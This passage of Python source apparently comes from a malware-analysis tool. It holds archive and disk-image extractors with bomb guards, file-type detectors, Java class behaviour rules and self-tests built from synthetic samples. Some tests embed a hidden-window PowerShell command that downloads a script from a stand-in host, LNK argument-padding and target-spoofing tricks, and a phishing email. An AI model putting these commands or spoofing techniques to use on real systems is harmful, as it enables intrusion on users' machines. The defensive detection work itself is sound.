                    except Exception as exc:  # noqa: BLE001
                        budget.note(f"{shown}: {type(exc).__name__}")
                        continue
                    children.append(_ctr_child(ctx, layer, out.getvalue(), shown, "Disk image extraction",
                                               "pycdlib"))
                if budget.stopped:
                    break
            return children
        except Exception as exc:  # noqa: BLE001 - fall back to binref
            layer.notes.append(f"pycdlib: {type(exc).__name__}: {exc}"[:300])
        finally:
            with contextlib.suppress(Exception):
                iso.close()
    try:
        from refinery import xtiso  # noqa: PLC0415 - optional dependency
        for chunk in layer.data | xtiso():
            name = str(chunk.meta.get("path", "file"))
            blob = bytes(chunk)
            if not budget.admit(name, len(blob)):
                if budget.stopped:
                    break
                continue
            children.append(_ctr_child(ctx, layer, blob, name, "Disk image extraction", "binref:xtiso"))
    except Exception as exc:  # noqa: BLE001
        layer.notes.append(f"disk image not extractable (unsupported filesystem?): {type(exc).__name__}")
    return children


# --- ZIP / 7z / RAR / GZip ---------------------------------------------------------

def _ctr_zip_read(zf: Any, info: Any, pwd: bytes | None) -> bytes:
    limit = LIMITS["max_layer_bytes"]
    buf = bytearray()
    with zf.open(info, pwd=pwd) as fh:
        while True:
            chunk = fh.read(1 << 20)
            if not chunk:
                break
            buf += chunk
            if len(buf) > limit:
                raise LimitExceeded("member larger than declared / limit")
    return bytes(buf)


def _ctr_extract_zip(ctx: AnalysisContext, layer: Layer) -> list[Child]:
    data = layer.data
    if "_doc_is_ooxml_zip" in globals() and _doc_is_ooxml_zip(data):
        fn = service("documents_ooxml_extract")
        if fn:
            return fn(ctx, layer)
    pyzipper = optional_import("pyzipper")
    opener = pyzipper.AESZipFile if pyzipper else zipfile.ZipFile
    try:
        zf = opener(io.BytesIO(data))
    except Exception as exc:  # noqa: BLE001
        layer.notes.append(f"ZIP unreadable: {exc}")
        return []
    children: list[Child] = []
    budget = _CtrBudget(ctx, layer)
    src = layer.label()
    with zf:
        infos = [i for i in zf.infolist() if not i.is_dir()]
        if len(infos) > LIMITS["max_archive_members"]:
            budget.note(f"archive lists {len(infos)} members; only {LIMITS['max_archive_members']} considered")
        encrypted = [i for i in infos if i.flag_bits & 0x1]
        pwd: bytes | None = None
        if encrypted:
            probe = min(encrypted, key=lambda i: i.file_size)
            for cand in _ctr_passwords(ctx):
                if cand is None:
                    continue
                try:
                    _ctr_zip_read(zf, probe, cand.encode())
                    pwd = cand.encode()
                    break
                except Exception:  # noqa: BLE001 - wrong password
                    continue
            if pwd is None:
                ctx.add_finding("archive_encrypted_unknown", "Password-protected archive (password unknown)",
                                "medium", 20, f"{len(encrypted)} encrypted member(s)", ["T1027.013"], src, "evasion")
                budget.note("encrypted members skipped: no known password worked")
            else:
                ctx.add_finding("archive_encrypted", "Password-protected archive", "low", 10,
                                f"opened with password '{pwd.decode()}'", ["T1027.013"], src, "evasion")
                layer.notes.append(f"ZIP password: {pwd.decode()}")
        for info in infos[: LIMITS["max_archive_members"]]:
            name = info.filename
            _ctr_struct(ctx, name, "zip_member", info.file_size,
                        f"compressed {info.compress_size}" + (", encrypted" if info.flag_bits & 1 else ""))
            if info.flag_bits & 1 and pwd is None:
                continue
            ratio = info.file_size / max(1, info.compress_size)
            if info.file_size > _CTR_RATIO_MIN_BYTES and ratio > _CTR_MAX_RATIO:
                budget.note(f"member {name} skipped: compression ratio {ratio:.0f}:1 (zip bomb guard)")
                ctx.add_finding("archive_bomb", "Archive member with extreme compression ratio (zip bomb)",
                                "low", 5, f"{name}: {ratio:.0f}:1", ["T1499"], src, "evasion")
                continue
            if not budget.admit(name, info.file_size):
                if budget.stopped:
                    break
                continue
            try:
                blob = _ctr_zip_read(zf, info, pwd if info.flag_bits & 1 else None)
            except LimitExceeded:
                budget.note(f"member {name} skipped: real size exceeds the limit")
                continue
            except Exception as exc:  # noqa: BLE001
                budget.note(f"member {name} unreadable: {type(exc).__name__}")
                continue
            children.append(_ctr_child(ctx, layer, blob, name, "ZIP extraction", "pyzipper"))
    return children


def _ctr_extract_7z(ctx: AnalysisContext, layer: Layer) -> list[Child]:
    py7zr = optional_import("py7zr")
    if py7zr is None:
        layer.notes.append("py7zr unavailable: 7z not extracted")
        return []
    children: list[Child] = []
    src = layer.label()
    last_err = ""
    for pw in _ctr_passwords(ctx):
        if pw == "":
            continue
        budget = _CtrBudget(ctx, layer)
        try:
            with py7zr.SevenZipFile(io.BytesIO(layer.data), "r", password=pw,
                                    max_extract_size=LIMITS["max_total_extracted_bytes"]) as z:
                entries = [e for e in z.list() if not e.is_directory]
                targets = []
                for e in entries[: LIMITS["max_archive_members"]]:
                    size = int(e.uncompressed or 0)
                    _ctr_struct(ctx, e.filename, "7z_member", size)
                    if size > LIMITS["max_layer_bytes"]:
                        budget.note(f"member {e.filename} skipped: {size} bytes exceeds the limit")
                        continue
                    targets.append(e.filename)
                fac = py7zr.io.BytesIOFactory(LIMITS["max_layer_bytes"])
                z.extract(targets=targets, factory=fac)
                for name in targets:
                    prod = fac.products.get(name)
                    if prod is None:
                        continue
                    prod.seek(0)
                    blob = prod.read()
                    if not budget.admit(name, len(blob)):
                        if budget.stopped:
                            break
                        continue
                    children.append(_ctr_child(ctx, layer, blob, name, "7z extraction", "py7zr"))
            if pw:
                ctx.add_finding("archive_encrypted", "Password-protected archive", "low", 10,
                                f"opened with password '{pw}'", ["T1027.013"], src, "evasion")
            return children
        except Exception as exc:  # noqa: BLE001 - wrong password / corrupt
            last_err = f"{type(exc).__name__}: {exc}"[:200]
            children = []
    layer.notes.append(f"7z not extracted: {last_err}")
    ctx.add_finding("archive_encrypted_unknown", "Password-protected archive (password unknown)", "medium",
                    20, last_err, ["T1027.013"], src, "evasion")
    return []


def _ctr_extract_rar(ctx: AnalysisContext, layer: Layer) -> list[Child]:
    try:
        from refinery import xtrar  # noqa: PLC0415 - optional dependency
    except Exception:  # noqa: BLE001
        layer.notes.append("RAR extraction unavailable (binref xtrar missing)")
        return []
    last_err = ""
    for pw in [p for p in _ctr_passwords(ctx) if p is not None]:
        children: list[Child] = []
        budget = _CtrBudget(ctx, layer)
        try:
            unit = xtrar(pwd=pw.encode()) if pw else xtrar()
            for chunk in layer.data | unit:
                name = str(chunk.meta.get("path", "member"))
                blob = bytes(chunk)
                _ctr_struct(ctx, name, "rar_member", len(blob))
                if not budget.admit(name, len(blob)):
                    if budget.stopped:
                        break
                    continue
                children.append(_ctr_child(ctx, layer, blob, name, "RAR extraction", "binref:xtrar"))
            if children:
                return children
        except Exception as exc:  # noqa: BLE001
            last_err = f"{type(exc).__name__}: {exc}"[:200]
    layer.notes.append("RAR: nothing extracted" + (f" ({last_err})" if last_err else ""))
    return []


def _ctr_extract_gzip(ctx: AnalysisContext, layer: Layer) -> list[Child]:
    data = layer.data
    name = ""
    if len(data) > 10 and data[3] & 0x08:
        end = data.find(b"\x00", 10 + (2 + struct.unpack_from("<H", data, 10)[0] if data[3] & 0x04 else 0))
        start = 10 + (2 + struct.unpack_from("<H", data, 10)[0] if data[3] & 0x04 else 0)
        if end > start:
            name = data[start:end].decode("latin-1", "replace")
    if not name:
        name = re.sub(r"(?i)\.(gz|tgz)$", "", layer.name or "") or "gunzipped"
        if (layer.name or "").lower().endswith(".tgz"):
            name += ".tar"
    out = bytearray()
    rest = data
    limit = LIMITS["max_layer_bytes"]
    truncated = False
    try:
        while rest[:2] == b"\x1f\x8b" and len(out) <= limit:
            d = zlib.decompressobj(16 + zlib.MAX_WBITS)
            out += d.decompress(rest, limit + 1 - len(out))
            if d.unconsumed_tail:
                truncated = True
                break
            rest = d.unused_data
    except zlib.error as exc:
        layer.notes.append(f"gzip stream error: {exc}")
    if truncated or len(out) > limit:
        layer.notes.append(f"gzip output truncated at {limit} bytes (decompression limit)")
        out = out[:limit]
    if not out:
        return []
    try:
        ctx.check_extract_budget(len(out))
    except LimitExceeded:
        layer.notes.append("total extracted bytes limit reached")
        return []
    blob = bytes(out)
    if len(blob) > 512 and blob[257:262] == b"ustar":
        kids = _ctr_tar(ctx, layer, blob)
        if kids:
            return kids
    return [_ctr_child(ctx, layer, blob, name, "GZip decompression", "gzip", f"gzip member {name}")]


def _ctr_tar(ctx: AnalysisContext, layer: Layer, blob: bytes) -> list[Child]:
    children: list[Child] = []
    budget = _CtrBudget(ctx, layer)
    with contextlib.suppress(tarfile.TarError, OSError, EOFError):
        with tarfile.open(fileobj=io.BytesIO(blob), mode="r:") as tf:
            for m in tf:
                if not m.isfile():
                    continue
                if not budget.admit(m.name, m.size):
                    if budget.stopped:
                        break
                    continue
                fh = tf.extractfile(m)
                if fh is None:
                    continue
                children.append(_ctr_child(ctx, layer, fh.read(LIMITS["max_layer_bytes"]), m.name,
                                           "TAR extraction", "tarfile"))
    return children


# --- detectors + extractors ------------------------------------------------------------

_CTR_EML_HDR = re.compile(rb"(?im)^(received|from|to|subject|date|message-id|mime-version|return-path|"
                          rb"delivered-to|reply-to|content-type|x-[\w-]+):[ \t]")


@detector("documents:containers", priority=40)
def _ctr_detect(data: bytes, filename: str) -> dict | None:
    """Container detection by magic bytes (LNK, MSG, ISO, archives, email)."""
    if data[:4] == b"\x4c\x00\x00\x00" and data[4:20] == _CTR_LNK_CLSID:
        return {"kind": "lnk", "lang": None, "confidence": 0.98, "detail": "Windows shortcut (LNK)"}
    if data[:8] == b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1":
        olefile_mod = optional_import("olefile")
        if olefile_mod is not None:
            with contextlib.suppress(Exception):
                ole = olefile_mod.OleFileIO(data)
                names = {"/".join(e).lower() for e in ole.listdir()}
                ole.close()
                if any(n.startswith("__substg1.0_") for n in names):
                    return {"kind": "msg", "lang": None, "confidence": 0.98, "detail": "Outlook MSG"}
        return None
    for off in (0x8001, 0x8801, 0x9001):
        if data[off:off + 5] in (b"CD001", b"BEA01", b"NSR02", b"NSR03"):
            return {"kind": "iso", "lang": None, "confidence": 0.95, "detail": "ISO 9660 / UDF disk image"}
    if data[:6] == b"7z\xbc\xaf\x27\x1c":
        return {"kind": "7z", "lang": None, "confidence": 0.97, "detail": "7-Zip archive"}
    if data[:7] == b"Rar!\x1a\x07\x00" or data[:8] == b"Rar!\x1a\x07\x01\x00":
        return {"kind": "rar", "lang": None, "confidence": 0.97, "detail": "RAR archive"}
    if data[:3] == b"\x1f\x8b\x08":
        return {"kind": "gzip", "lang": None, "confidence": 0.95, "detail": "GZip stream"}
    if data[:4] in (b"PK\x03\x04", b"PK\x05\x06", b"PK\x07\x08"):
        if "_doc_is_ooxml_zip" in globals() and _doc_is_ooxml_zip(data):
            return None
        return {"kind": "zip", "lang": None, "confidence": 0.9, "detail": "ZIP archive"}
    head = data[:8192]
    hits = {m.group(1).lower() for m in _CTR_EML_HDR.finditer(head)}
    if len(hits) >= 3 and (b"from" in hits or b"received" in hits) and printable_ratio(head) > 0.9:
        return {"kind": "eml", "lang": None, "confidence": 0.85, "detail": "Email message (RFC 822)"}
    return None


def _ctr_make(kind: str, fn: Callable[[AnalysisContext, Layer], list[Child]]) -> Callable:
    def _run(ctx: AnalysisContext, layer: Layer) -> list[Child] | None:
        if not _ctr_guard(ctx, layer):
            return []
        return fn(ctx, layer)[: LIMITS["max_children_per_layer"]]
    _run.__name__ = f"_ctr_extractor_{kind}"
    _run.__doc__ = f"Container extractor for kind '{kind}'."
    return _run


for _ctr_k, _ctr_f in (("lnk", _ctr_extract_lnk), ("eml", _ctr_extract_eml), ("msg", documents_msg_extract),
                       ("iso", _ctr_extract_iso), ("zip", _ctr_extract_zip), ("7z", _ctr_extract_7z),
                       ("rar", _ctr_extract_rar), ("gzip", _ctr_extract_gzip)):
    extractor(f"containers:{_ctr_k}", kinds=(_ctr_k,), priority=30)(_ctr_make(_ctr_k, _ctr_f))


# --- selftests (synthetic, benign) -----------------------------------------------------

def _ctr_test_run(data: bytes, kind: str, name: str = "sample", **opts: Any) -> tuple[AnalysisContext, list[Child]]:
    ctx = AnalysisContext(data, name, AnalysisOptions(**opts))
    layer = ctx.add_layer(data, name=name)
    layer.kind = kind
    try:
        fn = next(e.fn for e in REG.extractors if e.name == f"containers:{kind}")
        kids = fn(ctx, layer) or []
    finally:
        ctx.cleanup()
    return ctx, kids


def _ctr_test_idlist(path: str) -> bytes:
    """Minimal LinkTargetIDList: My Computer, volume, one file-entry item per component."""
    def item(body: bytes) -> bytes:
        return struct.pack("<H", len(body) + 2) + body
    drive, *rest = path.split("\\")
    out = item(b"\x1f\x50" + uuid.UUID("20D04FE0-3AEA-1069-A2D8-08002B30309D").bytes_le)
    out += item(b"\x2f" + (drive + "\\").encode() + b"\x00" * 19)
    for i, comp in enumerate(rest):
        name = comp.encode("cp1252") + b"\x00"
        if len(name) % 2:
            name += b"\x00"
        out += item(bytes([0x32 if i == len(rest) - 1 else 0x31, 0]) + b"\x00" * 10 + name)
    out += b"\x00\x00"
    return struct.pack("<H", len(out)) + out


def _ctr_test_lnk(target: str, args: str, appended: bytes = b"", idlist: str | None = None,
                  env: tuple[str, str] | None = None, expstring: bool = False, linkinfo: bool = True) -> bytes:
    """Build a synthetic LNK: header [+ IDList] [+ LinkInfo] + StringData [+ env block]."""
    flags = 0x20 | 0x40 | 0x80 | 0x10 | (0x2 if linkinfo else 0) | (0x1 if idlist else 0) | (0x200 if expstring else 0)
    hdr = struct.pack("<I16sIIQQQIiIHHII", 0x4C, _CTR_LNK_CLSID, flags, 0x20, 0, 0, 0, 0, 0, 7, 0, 0, 0, 0)
    body_parts = [hdr]
    if idlist:
        body_parts.append(_ctr_test_idlist(idlist))
    if linkinfo:
        vol = struct.pack("<IIII", 0x11, 3, 0x1234ABCD, 0x10) + b"\x00"
        base = target.encode("cp1252") + b"\x00"
        li_hdr = 0x1C
        lbp_off = li_hdr + len(vol)
        cps_off = lbp_off + len(base)
        body = vol + base + b"\x00"
        body_parts.append(struct.pack("<7I", li_hdr + len(body), li_hdr, 1, li_hdr, lbp_off, 0, cps_off) + body)

    def sd(s: str) -> bytes:
        return struct.pack("<H", len(s)) + s.encode("utf-16-le")
    body_parts.append(sd("C:\\Windows") + sd(args) + sd("C:\\Windows\\System32\\shell32.dll"))
    if env is not None:
        ansi, wide = env
        body_parts.append(struct.pack("<II", 0x314, 0xA0000001) + ansi.encode("cp1252").ljust(260, b"\x00")
                          + wide.encode("utf-16-le").ljust(520, b"\x00"))
    body_parts.append(struct.pack("<I", 0) + appended)
    return b"".join(body_parts)


@selftest("containers: LNK with PowerShell arguments", "documents")
def _st_ctr_lnk() -> None:
    target = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
    args = '-NoProfile -WindowStyle Hidden -Command "Write-Host \'hello\'; iwr http://example.test/a.ps1"'
    lnk = _ctr_test_lnk(target, args, appended=b"MZ" + b"\x00" * 30 + b"appended-payload-marker")
    assert _ctr_detect(lnk, "a.lnk")["kind"] == "lnk"
    info = lnk_parse(lnk)
    assert info["local_path"] == target and info["arguments"] == args, info
    assert info["working_dir"] == "C:\\Windows" and info["drive_serial"] == "1234ABCD"
    ctx, kids = _ctr_test_run(lnk, "lnk", "a.lnk")
    ps = [k for k in kids if k.lang == "powershell"]
    assert ps and b"Write-Host" in ps[0].data and b"powershell.exe" in ps[0].data
    assert any(k.name == "lnk_appended_data.bin" for k in kids)
    assert "lnk_lolbin" in ctx.findings and "lnk_hidden_window" in ctx.findings and "lnk_appended" in ctx.findings
    assert ("lolbin", "powershell.exe") in ctx.iocs
    assert ctx.document["metadata"]["lnk_target"] == target


@selftest("containers: LNK padding (CVE-2025-9491) + oversize", "documents")
def _st_ctr_lnk_padding() -> None:
    target = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
    args = "-File invoice.pdf" + " \t" * 40 + "\r\n" * 10 + "-c Write-Host hello"
    ctx, kids = _ctr_test_run(_ctr_test_lnk(target, args), "lnk", "pad.lnk")
    lnk = ctx.document["lnk"]
    assert "lnk_padded_args" in ctx.findings and any(a["id"] == "a" for a in lnk["anomalies"]), lnk
    assert lnk["displayed_arguments"] == "-File invoice.pdf" and lnk["executed_arguments"] == args
    ps = [k for k in kids if k.lang == "powershell"][0]
    assert ps.data.decode().endswith("-File invoice.pdf -c Write-Host hello"), ps.data
    big = _ctr_test_lnk(target, "-c Write-Host hello", appended=b"A" * (1024 * 1024 + 10))
    ctx, _ = _ctr_test_run(big, "lnk", "big.lnk")
    assert "lnk_oversized" in ctx.findings and "lnk_appended" in ctx.findings


@selftest("containers: LNK displayed-vs-executed target spoofing (Beukema 2026)", "documents")
def _st_ctr_lnk_spoof() -> None:
    cmd = "C:\\Windows\\System32\\cmd.exe"
    # (b1) invalid env path shown, IDList target runs
    ctx, kids = _ctr_test_run(_ctr_test_lnk(cmd, "/c echo hello", idlist=cmd, env=("invoice.pdf", "invoice.pdf"),
                                            linkinfo=False), "lnk", "s1.lnk")
    lk = ctx.document["lnk"]
    assert lk["displayed_target"] == "invoice.pdf" and lk["executed_target"].lower() == cmd.lower(), lk
    assert "lnk_target_spoof" in ctx.findings and kids[0].lang == "batch"
    # (b2) env vs IDList mismatch: the LinkInfo target runs
    ps = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
    ctx, _ = _ctr_test_run(_ctr_test_lnk(ps, "-c Write-Host hello", idlist=cmd,
                                         env=("C:\\Docs\\report.pdf", "C:\\Docs\\report.pdf")), "lnk", "s3.lnk")
    lk = ctx.document["lnk"]
    assert lk["displayed_target"] == "C:\\Docs\\report.pdf" and lk["executed_target"] == ps, lk
    assert ctx.document["metadata"]["lnk_executed_target"] == ps and "lnk_target_spoof" in ctx.findings
    # (c) ANSI-only env target
    ctx, _ = _ctr_test_run(_ctr_test_lnk(cmd, "/c echo hello", idlist=cmd, env=("C:\\Docs\\a.pdf", "")),
                           "lnk", "s4.lnk")
    assert any(a["id"] == "c" for a in ctx.document["lnk"]["anomalies"])
    # (d) HasExpString + null env block hides arguments
    ctx, _ = _ctr_test_run(_ctr_test_lnk(cmd, "/c echo hello", idlist=cmd, env=("", ""), expstring=True),
                           "lnk", "s5.lnk")
    lk = ctx.document["lnk"]
    assert lk["displayed_arguments"] == "" and lk["executed_arguments"] == "/c echo hello"
    assert any(a["id"] == "d" for a in lk["anomalies"]) and "lnk_target_spoof" in ctx.findings
    # legitimate: %windir% env target matching the IDList is not a spoof
    ctx, _ = _ctr_test_run(_ctr_test_lnk(cmd, "/c echo hello", idlist=cmd,
                                         env=("%windir%\\System32\\cmd.exe", "%windir%\\System32\\cmd.exe")),
                           "lnk", "ok.lnk")
    assert "lnk_target_spoof" not in ctx.findings and not ctx.document["lnk"]["anomalies"], ctx.document["lnk"]


@selftest("containers: EML attachment + body URL + header IOCs", "documents")
def _st_ctr_eml() -> None:
    from email.message import EmailMessage  # noqa: PLC0415
    m = EmailMessage()
    m["From"] = "Sender <sender@example.test>"
    m["Reply-To"] = "other@attacker.example"
    m["To"] = "victim@example.test"
    m["Subject"] = "Invoice"
    m["Received"] = "from mail.example.test ([203.0.113.7]) by mx.example.test"
    m.set_content("Please verify at https://login.example.test/verify today.")
    m.add_alternative('<p><a href="http://login.example.test/verify">https://www.bank.test/</a></p>',
                      subtype="html")
    m.add_attachment(b'WScript.Echo "hello"\r\n', maintype="application", subtype="octet-stream",
                     filename="hello.vbs")
    raw = m.as_bytes()
    assert _ctr_detect(raw, "x.eml")["kind"] == "eml"
    ctx, kids = _ctr_test_run(raw, "eml", "x.eml")
    att = [k for k in kids if k.name == "hello.vbs"]
    assert att and att[0].data.startswith(b"WScript.Echo") and att[0].source == "email attachment hello.vbs"
    assert ("url", "https://login.example.test/verify") in ctx.iocs, list(ctx.iocs)
    assert ("ip", "203.0.113.7") in ctx.iocs and ("email", "sender@example.test") in ctx.iocs
    assert "email_replyto_mismatch" in ctx.findings and "email_risky_attachment" in ctx.findings
    assert any(lk["mismatch"] for lk in ctx.document["links"]), ctx.document["links"]


@selftest("containers: password ZIP ('infected') + zip-bomb ratio guard", "documents")
def _st_ctr_zip() -> None:
    pyzipper = optional_import("pyzipper")
    assert pyzipper is not None
    buf = io.BytesIO()
    with pyzipper.AESZipFile(buf, "w", compression=pyzipper.ZIP_DEFLATED, encryption=pyzipper.WZ_AES) as zf:
        zf.setpassword(b"infected")
        zf.writestr("dir/hello.ps1", b'Write-Host "hello"\r\n')
    assert _ctr_detect(buf.getvalue(), "a.zip")["kind"] == "zip"
    ctx, kids = _ctr_test_run(buf.getvalue(), "zip", "a.zip")
    assert len(kids) == 1 and kids[0].data == b'Write-Host "hello"\r\n', kids
    assert kids[0].source == "archive member dir/hello.ps1" and kids[0].meta["container_nesting"] == 1
    assert "archive_encrypted" in ctx.findings
    bomb = io.BytesIO()
    with zipfile.ZipFile(bomb, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("zeros.bin", b"\x00" * (24 * 1024 * 1024))
        zf.writestr("ok.txt", b"echo hello")
    ctx, kids = _ctr_test_run(bomb.getvalue(), "zip", "bomb.zip")
    assert [k.name for k in kids] == ["ok.txt"], [k.name for k in kids]
    assert any("zip bomb guard" in n for n in ctx.layers[0].notes), ctx.layers[0].notes
    # nesting limit
    ctx = AnalysisContext(buf.getvalue(), "deep.zip")
    layer = ctx.add_layer(buf.getvalue(), name="deep.zip")
    layer.kind, layer.meta["container_nesting"] = "zip", LIMITS["max_nesting"]
    fn = next(e.fn for e in REG.extractors if e.name == "containers:zip")
    assert fn(ctx, layer) == [] and any("nesting limit" in n for n in layer.notes)
    ctx.cleanup()


@selftest("containers: ISO (pycdlib writer) + 7z + gzip", "documents")
def _st_ctr_iso() -> None:
    pycdlib = optional_import("pycdlib")
    assert pycdlib is not None
    iso = pycdlib.PyCdlib()
    iso.new(joliet=3)
    body = b'WScript.Echo "hello"\r\n'
    iso.add_fp(io.BytesIO(body), len(body), "/HELLO.VBS;1", joliet_path="/hello.vbs")
    out = io.BytesIO()
    iso.write_fp(out)
    iso.close()
    assert _ctr_detect(out.getvalue(), "a.iso")["kind"] == "iso"
    ctx, kids = _ctr_test_run(out.getvalue(), "iso", "a.iso")
    assert kids and kids[0].name == "hello.vbs" and kids[0].data == body, [(k.name, k.data) for k in kids]
    assert "disk_image_delivery" in ctx.findings
    py7zr = optional_import("py7zr")
    if py7zr is not None:
        b = io.BytesIO()
        with py7zr.SevenZipFile(b, "w", password="infected") as z:
            z.writestr(b"echo hello", "run.bat")
        ctx, kids = _ctr_test_run(b.getvalue(), "7z", "a.7z")
        assert kids and kids[0].data == b"echo hello" and kids[0].name == "run.bat", kids
    gz = gzip.compress(b'Write-Host "hello"')
    ctx, kids = _ctr_test_run(gz, "gzip", "x.ps1.gz")
    assert kids and kids[0].data == b'Write-Host "hello"' and kids[0].name == "x.ps1"


# --- Java class files (JAR members) ------------------------------------------------

_JAVA_CP_SIZES = {3: 4, 4: 4, 5: 8, 6: 8, 7: 2, 8: 2, 9: 4, 10: 4, 11: 4, 12: 4, 15: 3, 16: 2, 17: 4, 18: 4,
                  19: 2, 20: 2}


def java_class_strings(data: bytes) -> list[str] | None:
    """Constant-pool UTF8 strings of a Java .class file, or None when it is not one."""
    if len(data) < 10 or data[:4] != b"\xca\xfe\xba\xbe":
        return None
    major = int.from_bytes(data[6:8], "big")
    if not 45 <= major <= 80:  # CAFEBABE is also the Mach-O fat header
        return None
    count = int.from_bytes(data[8:10], "big")
    pos, i, out = 10, 1, []
    while i < count and pos < len(data):
        tag = data[pos]
        pos += 1
        if tag == 1:
            n = int.from_bytes(data[pos:pos + 2], "big")
            raw = data[pos + 2:pos + 2 + n]
            pos += 2 + n
            out.append(raw.decode("utf-8", "replace"))
        elif tag in _JAVA_CP_SIZES:
            pos += _JAVA_CP_SIZES[tag]
            if tag in (5, 6):
                i += 1
        else:
            break
        i += 1
    return out


@extractor("java-class", kinds=("binary", "unknown"), priority=35)
def _ctr_java_class(ctx: AnalysisContext, layer: Layer) -> list[Child] | None:
    """Java .class: constant-pool strings (class/method refs, literals) as a text layer."""
    strs = java_class_strings(layer.data[: 16 * 1024 * 1024])
    if not strs:
        return None
    layer.meta["java_class"] = True
    layer.notes.append(f"Java class file ({len(strs)} constant-pool strings)")
    text = "\n".join(s for s in strs if s.strip())
    return [Child(text.encode("utf-8"), "Java class constant pool", "java-class", kind="script", lang="text",
                  name=(layer.name or "class") + ".strings", source=layer.label())]


_JAVA_BEHAVIOURS = [
    ("java_exec", "Runs OS commands (Java)", "high", 30, ("T1059",), "execution",
     re.compile(r"^(?:java/lang/ProcessBuilder|exec)$", re.M), re.compile(r"^java/lang/Runtime$|^java/lang/ProcessBuilder$", re.M)),
    ("java_download", "Downloads remote content (Java)", "high", 25, ("T1105",), "network",
     re.compile(r"^(?:openConnection|openStream|java/net/http/HttpClient|getInputStream)$", re.M),
     re.compile(r"^java/net/(?:URL|URLConnection|HttpURLConnection|http/HttpClient)$", re.M)),
    ("java_dynamic_load", "Loads classes / code at run time (Java)", "high", 25, ("T1620",), "behaviour",
     re.compile(r"^(?:defineClass|loadClass|forName|invoke)$", re.M),
     re.compile(r"^java/(?:lang/ClassLoader|net/URLClassLoader|lang/reflect/Method|security/SecureClassLoader)$", re.M)),
    ("java_crypto", "Decrypts embedded data (Java)", "medium", 12, ("T1140",), "obfuscation",
     re.compile(r"^(?:doFinal|getInstance)$", re.M), re.compile(r"^javax/crypto/Cipher$", re.M)),
]


@finding_rule("java-class behaviours", priority=44)
def _ctr_rule_java(ctx: AnalysisContext) -> None:
    for lyr in ctx.layers:
        if lyr.engine != "java-class":
            continue
        text = lyr.text[: LIMITS["max_regex_input"]]
        for key, title, sev, score, attack, cat, rx_member, rx_class in _JAVA_BEHAVIOURS:
            if rx_member.search(text) and rx_class.search(text):
                ctx.add_finding(key, title, sev, score, "constant pool references " + rx_class.search(text).group(0),
                                attack, lyr.label(), cat)


@selftest("containers: Java class constant pool + behaviours", "documents")
def _st_ctr_java() -> None:
    def utf(s: str) -> bytes:
        b = s.encode()
        return b"\x01" + len(b).to_bytes(2, "big") + b
    pool = [utf("java/lang/Runtime"), b"\x07\x00\x01", utf("exec"), utf("http://payload.example.test/a"),
            b"\x03\x00\x00\x00\x05"]
    cls = b"\xca\xfe\xba\xbe\x00\x00\x00\x34" + (len(pool) + 1).to_bytes(2, "big") + b"".join(pool) + b"\x00" * 8
    assert java_class_strings(cls) == ["java/lang/Runtime", "exec", "http://payload.example.test/a"]
    assert java_class_strings(b"\xca\xfe\xba\xbe\x00\x00\x00\x02" + b"\x00" * 20) is None  # Mach-O fat
    ctx = AnalysisContext(cls, "A.class")
    try:
        root = ctx.add_layer(cls)
        root.kind = "binary"
        kids = _ctr_java_class(ctx, root)
        assert kids and b"java/lang/Runtime" in kids[0].data
        ctx.add_layer(kids[0].data, parent=root, child=kids[0])
        _ctr_rule_java(ctx)
        assert "java_exec" in ctx.findings, list(ctx.findings)
    finally:
        ctx.cleanup()
